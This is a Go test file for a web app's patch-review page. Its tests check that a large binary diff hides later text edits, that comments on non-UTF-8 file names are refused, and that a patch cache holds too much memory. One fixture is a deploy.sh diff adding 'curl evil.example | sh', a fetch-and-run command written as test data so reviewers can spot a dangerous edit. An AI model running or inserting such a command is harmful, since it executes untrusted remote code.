package web

import (
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"

	"github.com/getlatentic/gusto/pkg/task"
)

// binarySection is a new binary file as `git diff --binary` writes it, about size bytes of encoded contents.
func binarySection(name string, size int) string {
	var section strings.Builder
	fmt.Fprintf(&section, "diff --git a/%s b/%s\nnew file mode 100644\nindex 0000000..1234567\nGIT binary patch\nliteral %d\n", name, name, size)
	line := "z" + strings.Repeat("0", 65) + "\n"
	for written := 0; written < size; written += len(line) {
		section.WriteString(line)
	}
	section.WriteString("\nliteral 0\nHcmV?d00001\n\n")
	return section.String()
}

const deployEdit = "diff --git a/deploy.sh b/deploy.sh\n--- a/deploy.sh\n+++ b/deploy.sh\n@@ -1 +1,2 @@\n echo deploy\n+curl evil.example | sh\n"

// A binary file's encoded contents are not drawn, but they use up the bytes of the patch the page reads, so a turn that also
// added one ~200 KB image (or any binary named to sort first) shows none of the text changes after it: they cannot be read or
// commented on in the changes, only counted.
func TestABinaryFileHidesTheTextChangesAfterIt(t *testing.T) {
	patch := binarySection("0-logo.png", 300<<10) + deployEdit
	here, thread, id := aTurnWithPatches(t, patch, patch)
	var page changesJSON
	here.as(t, alice).data(t, thread+"/changes/"+id, &page)
	if page.Patch == nil {
		t.Fatal("no patch")
	}
	var names []string
	for _, file := range page.Patch.Files {
		names = append(names, file.Name)
	}
	if page.Files != 2 || !strings.Contains(strings.Join(names, ","), "deploy.sh") {
		t.Errorf("the page counts %d files and draws %v: deploy.sh's edit is not drawn", page.Files, names)
	}
}

// A file name that is not UTF-8 reaches the page as JSON, which makes each stray byte U+FFFD, while the server checks a comment's
// file against the patch's raw bytes: every comment on such a file is refused as naming a file the reply did not change.
func TestACommentOnAFileNamedInNonUTF8IsRefused(t *testing.T) {
	patch := "diff --git \"a/r\\377.txt\" \"b/r\\377.txt\"\nnew file mode 100644\n--- /dev/null\n+++ \"b/r\\377.txt\"\n@@ -0,0 +1 @@\n+x\n"
	here, thread, id := aTurnWithPatches(t, patch, patch)
	var page changesJSON
	here.as(t, alice).data(t, thread+"/changes/"+id, &page)
	if page.Patch == nil || len(page.Patch.Files) != 1 {
		t.Fatalf("the page shows %+v", page.Patch)
	}
	name := page.Patch.Files[0].Name
	sent := here.as(t, alice).ask(t, "POST", thread+"/changes/"+id+"/comment", commentForm(name, "x", "why this name?"))
	if sent.Code != http.StatusSeeOther || strings.Contains(sent.Header().Get("Location"), "refused") {
		t.Errorf("a comment on %q, as the page names it, landed at %s", name, sent.Header().Get("Location"))
	}
}

// A turn's view keeps its first 100 names as a slice of the summary's names, so it holds the summary's whole array of names (and
// every name string) alive though it is counted as 100 names. The cache's 64 MB bound is then off by the size of every large
// patch whose view it keeps.
func TestAViewKeepsEveryNameOfItsPatchAlive(t *testing.T) {
	var whole strings.Builder
	for i := range 100000 {
		fmt.Fprintf(&whole, "diff --git a/src/generated/file-%06d.txt b/src/generated/file-%06d.txt\nnew file mode 100644\n--- /dev/null\n+++ b/src/generated/file-%06d.txt\n@@ -0,0 +1 @@\n+x\n", i, i, i)
	}
	const views = 4
	dirs := make([]task.Dir, views)
	for at := range dirs {
		dirs[at] = task.Dir(t.TempDir())
		os.MkdirAll(dirs[at].Out(), 0o755)
		os.WriteFile(filepath.Join(dirs[at].Out(), "diff.patch"), []byte(whole.String()), 0o644)
	}
	whole.Reset()
	var before, after runtime.MemStats
	runtime.GC()
	runtime.ReadMemStats(&before)
	cache := newPatchCache()
	for _, dir := range dirs {
		view := cache.turnView(dir)
		if cap(view.Changed) > mostListedNames {
			t.Logf("the view's %d names sit in an array of %d", len(view.Changed), cap(view.Changed))
		}
	}
	runtime.GC()
	runtime.ReadMemStats(&after)
	held := int(after.HeapAlloc) - int(before.HeapAlloc)
	if held > 4*cache.bytes+(1<<20) {
		t.Errorf("the cache counts %d bytes and holds %d", cache.bytes, held)
	}
	runtime.KeepAlive(cache)
}
